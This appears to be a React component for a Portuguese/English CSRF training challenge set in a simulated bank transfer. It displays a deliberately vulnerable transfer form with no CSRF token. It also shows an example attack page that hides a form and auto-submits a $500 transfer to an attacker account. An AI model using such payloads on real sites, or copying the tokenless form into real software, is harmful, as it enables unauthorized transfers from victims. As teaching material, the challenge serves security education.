'use client';

import { useState } from 'react';
import TerminalWindow from '@/components/TerminalWindow';

interface CSRFChallengeProps {
  onComplete: () => void;
  completed: boolean;
}

export default function CSRFChallenge({ onComplete, completed }: CSRFChallengeProps) {
  const [currentStep, setCurrentStep] = useState(1);
  const [userBalance, setUserBalance] = useState(1000);
  const [attackerBalance, setAttackerBalance] = useState(0);
  const [sessionToken] = useState('abc123def456');
  const [csrfPayload, setCsrfPayload] = useState('');
  const [showVulnerableForm, setShowVulnerableForm] = useState(false);
  const [showExploit, setShowExploit] = useState(false);
  const [exploitSuccess, setExploitSuccess] = useState(false);

  const vulnerableFormHTML = `<!DOCTYPE html>
<html>
<head>
    <title>Vulnerable Bank Transfer</title>
</head>
<body>
    <h2>Bank Transfer System</h2>
    <form action="/transfer" method="POST">
        <input type="hidden" name="session" value="${sessionToken}">
        <label>To Account:</label>
        <input type="text" name="to_account" required>
        <label>Amount:</label>
        <input type="number" name="amount" required>
        <button type="submit">Transfer Money</button>
    </form>
</body>
</html>`;

  const maliciousHTML = `<!DOCTYPE html>
<html>
<head>
    <title>Innocent Looking Page</title>
</head>
<body>
    <h1>Click here for free prizes!</h1>
    <img src="cute-cat.jpg" alt="Cute Cat">

    <form id="csrf-attack" action="http://vulnerable-bank.com/transfer" method="POST" style="display:none;">
        <input type="hidden" name="session" value="${sessionToken}">
        <input type="hidden" name="to_account" value="attacker123">
        <input type="hidden" name="amount" value="500">
    </form>

    <script>
        document.getElementById('csrf-attack').submit();
    </script>
</body>
</html>`;

  const handleExploitSubmit = () => {
    const expectedPayloads = [
      'attacker123',
      '500',
      sessionToken,
      'csrf-attack',
      'auto-submit'
    ];

    const payloadLower = csrfPayload.toLowerCase();
    const hasRequiredElements = expectedPayloads.some(payload => 
      payloadLower.includes(payload.toLowerCase())
    );

    if (hasRequiredElements && payloadLower.includes('form') && payloadLower.includes('hidden')) {
      setExploitSuccess(true);
      setUserBalance(500);
      setAttackerBalance(500);
      if (!completed) {
        onComplete();
      }
    }
  };

  const simulateCSRFAttack = () => {
    setUserBalance(500);
    setAttackerBalance(500);
    setExploitSuccess(true);
    if (!completed) {
      onComplete();
    }
  };

  return (
    <div className="space-y-8">
      {/* Challenge Overview */}
      <TerminalWindow title="csrf_challenge.py">
        <div className="p-6">
          <div className="text-green-400 mb-4">
            <span className="text-red-500">root@advanced:~$</span> python csrf_challenge.py --info
          </div>
          
          <div className="space-y-4 text-green-400/90">
            <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
              <div className="text-blue-400 font-semibold mb-2">🎯 OBJECTIVE</div>
              <div className="text-blue-400/90 text-sm">
                Exploit a banking system to transfer money automatically.
              </div>
            </div>

            <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
              <div className="text-yellow-400 font-semibold mb-2">⚠️ CENÁRIO</div>
              <div className="text-yellow-400/90 text-sm">
                Um banco online não implementa proteção CSRF adequada. Os usuários autenticados 
                podem fazer transferências através de formulários POST simples. Você descobriu 
                que pode criar uma página maliciosa que força transferências automáticas.
              </div>
            </div>
          </div>
        </div>
      </TerminalWindow>

      {/* Step Navigation */}
      <div className="flex justify-center space-x-4 mb-6">
        {[1, 2, 3, 4].map((step) => (
          <button
            key={step}
            onClick={() => setCurrentStep(step)}
            className={`px-4 py-2 rounded transition-all duration-300 ${
              currentStep === step
                ? 'bg-green-500/30 border border-green-500 text-green-400'
                : 'bg-gray-500/20 border border-gray-500/30 text-gray-400 hover:bg-gray-500/30'
            }`}
          >
            Step {step}
          </button>
        ))}
      </div>

      {/* Step 1: Understanding the Vulnerability */}
      {currentStep === 1 && (
        <TerminalWindow title="step1_analysis.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> ./analyze_vulnerability --target bank-transfer
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400">
                <span className="text-blue-400">[INFO]</span> Analyzing target application...
              </div>
              
              <div className="p-4 bg-red-500/20 border border-red-500/50 rounded">
                <div className="text-red-400 font-semibold mb-2">🔍 VULNERABILIDADE ENCONTRADA</div>
                <div className="text-red-400/90 text-sm space-y-2">
                  <div>• Formulário de transferência não possui token CSRF</div>
                  <div>• Apenas validação de sessão básica</div>
                  <div>• Aceita requisições POST de qualquer origem</div>
                  <div>• Não verifica cabeçalho Referer</div>
                </div>
              </div>

              <button
                onClick={() => setShowVulnerableForm(true)}
                className="bg-green-500/20 border border-green-500 text-green-400 px-4 py-2 rounded hover:bg-green-500/30 transition-all duration-300"
              >
                View Code
              </button>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 2: Current System State */}
      {currentStep === 2 && (
        <TerminalWindow title="system_state.json">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> curl -X GET http://bank-api.com/accounts
            </div>
            
            <div className="space-y-4">
              <div className="grid md:grid-cols-2 gap-4">
                <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
                  <div className="text-blue-400 font-semibold mb-2">👤 CONTA DA VÍTIMA</div>
                  <div className="space-y-1 text-sm">
                    <div className="text-blue-400/90">Account: victim123</div>
                    <div className="text-blue-400/90">Balance: ${userBalance}</div>
                    <div className="text-blue-400/90">Session: {sessionToken}</div>
                    <div className="text-blue-400/90">Status: Logged In</div>
                  </div>
                </div>

                <div className="p-4 bg-red-500/20 border border-red-500/50 rounded">
                  <div className="text-red-400 font-semibold mb-2">🎯 CONTA DO ATACANTE</div>
                  <div className="space-y-1 text-sm">
                    <div className="text-red-400/90">Account: attacker123</div>
                    <div className="text-red-400/90">Balance: ${attackerBalance}</div>
                    <div className="text-red-400/90">Status: Waiting for transfer</div>
                  </div>
                </div>
              </div>

              <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
                <div className="text-yellow-400 font-semibold mb-2">🎯 OBJETIVO DO ATAQUE</div>
                <div className="text-yellow-400/90 text-sm">
                  Transferir $500 da conta da vítima (victim123) para a conta do atacante (attacker123) 
                  sem que a vítima perceba ou autorize explicitamente a transação.
                </div>
              </div>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 3: Create CSRF Exploit */}
      {currentStep === 3 && (
        <TerminalWindow title="csrf_exploit.html">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> nano csrf_exploit.html
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400/90 text-sm mb-4">
                Crie um payload HTML malicioso que execute automaticamente uma transferência CSRF. 
                O payload deve incluir os elementos necessários para explorar a vulnerabilidade.
              </div>

              <div className="space-y-2">
                <label className="text-green-400 text-sm">Seu Payload CSRF:</label>
                <textarea
                  value={csrfPayload}
                  onChange={(e) => setCsrfPayload(e.target.value)}
                  placeholder="Cole aqui seu payload HTML malicioso..."
                  className="w-full h-32 bg-black/50 border border-green-500/30 rounded p-3 text-green-400 text-sm font-mono resize-none focus:border-green-500 focus:outline-none"
                />
              </div>

              <div className="flex space-x-4">
                <button
                  onClick={handleExploitSubmit}
                  className="bg-red-500/20 border border-red-500 text-red-400 px-4 py-2 rounded hover:bg-red-500/30 transition-all duration-300"
                >
                  Test Exploit
                </button>
                
                <button
                  onClick={() => setShowExploit(true)}
                  className="bg-yellow-500/20 border border-yellow-500 text-yellow-400 px-4 py-2 rounded hover:bg-yellow-500/30 transition-all duration-300"
                >
                  Show Example
                </button>
              </div>

              {exploitSuccess && (
                <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                  <div className="text-green-400 font-semibold mb-2">✅ EXPLOIT SUCCESSFUL!</div>
                  <div className="text-green-400/90 text-sm">
                    CSRF attack executed successfully! Money transferred from victim to attacker.
                  </div>
                </div>
              )}
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 4: Results and Mitigation */}
      {currentStep === 4 && (
        <TerminalWindow title="attack_results.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> ./check_attack_results
            </div>
            
            <div className="space-y-4">
              {exploitSuccess ? (
                <>
                  <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                    <div className="text-green-400 font-semibold mb-2">🎉 ATAQUE BEM-SUCEDIDO!</div>
                    <div className="text-green-400/90 text-sm">
                      Você conseguiu explorar a vulnerabilidade CSRF e transferir $500 da vítima para o atacante.
                    </div>
                  </div>

                  <div className="grid md:grid-cols-2 gap-4">
                    <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
                      <div className="text-blue-400 font-semibold mb-2">👤 VÍTIMA (APÓS ATAQUE)</div>
                      <div className="space-y-1 text-sm">
                        <div className="text-blue-400/90">Balance: ${userBalance}</div>
                        <div className="text-red-400">Loss: -$500</div>
                      </div>
                    </div>

                    <div className="p-4 bg-red-500/20 border border-red-500/50 rounded">
                      <div className="text-red-400 font-semibold mb-2">🎯 ATACANTE (APÓS ATAQUE)</div>
                      <div className="space-y-1 text-sm">
                        <div className="text-red-400/90">Balance: ${attackerBalance}</div>
                        <div className="text-green-400">Gain: +$500</div>
                      </div>
                    </div>
                  </div>
                </>
              ) : (
                <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
                  <div className="text-yellow-400 font-semibold mb-2">⏳ AGUARDANDO EXPLOIT</div>
                  <div className="text-yellow-400/90 text-sm">
                    Complete o Step 3 para ver os resultados do ataque CSRF.
                  </div>
                </div>
              )}



              {exploitSuccess && (
                <button
                  onClick={simulateCSRFAttack}
                  className="bg-green-500/20 border border-green-500 text-green-400 px-6 py-2 rounded hover:bg-green-500/30 transition-all duration-300"
                >
                  ✓ Challenge Completed - Continue to Next Challenge
                </button>
              )}
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Modals */}
      {showVulnerableForm && (
        <div className="fixed inset-0 bg-black/80 flex items-center justify-center z-50 p-4">
          <div className="bg-black border border-green-500 rounded-lg max-w-2xl w-full max-h-[80vh] overflow-y-auto">
            <TerminalWindow title="vulnerable_form.html">
              <div className="p-6">
                <pre className="text-green-400/80 text-xs overflow-x-auto">
                  {vulnerableFormHTML}
                </pre>
                <button
                  onClick={() => setShowVulnerableForm(false)}
                  className="mt-4 bg-red-500/20 border border-red-500 text-red-400 px-4 py-2 rounded hover:bg-red-500/30 transition-all duration-300"
                >
                  Close
                </button>
              </div>
            </TerminalWindow>
          </div>
        </div>
      )}

      {showExploit && (
        <div className="fixed inset-0 bg-black/80 flex items-center justify-center z-50 p-4">
          <div className="bg-black border border-green-500 rounded-lg max-w-2xl w-full max-h-[80vh] overflow-y-auto">
            <TerminalWindow title="csrf_exploit_example.html">
              <div className="p-6">
                <div className="text-yellow-400 mb-4 text-sm">
                  Example payload:
                </div>
                <pre className="text-green-400/80 text-xs overflow-x-auto">
                  {maliciousHTML}
                </pre>
                <button
                  onClick={() => setShowExploit(false)}
                  className="mt-4 bg-red-500/20 border border-red-500 text-red-400 px-4 py-2 rounded hover:bg-red-500/30 transition-all duration-300"
                >
                  Close
                </button>
              </div>
            </TerminalWindow>
          </div>
        </div>
      )}
    </div>
  );
}
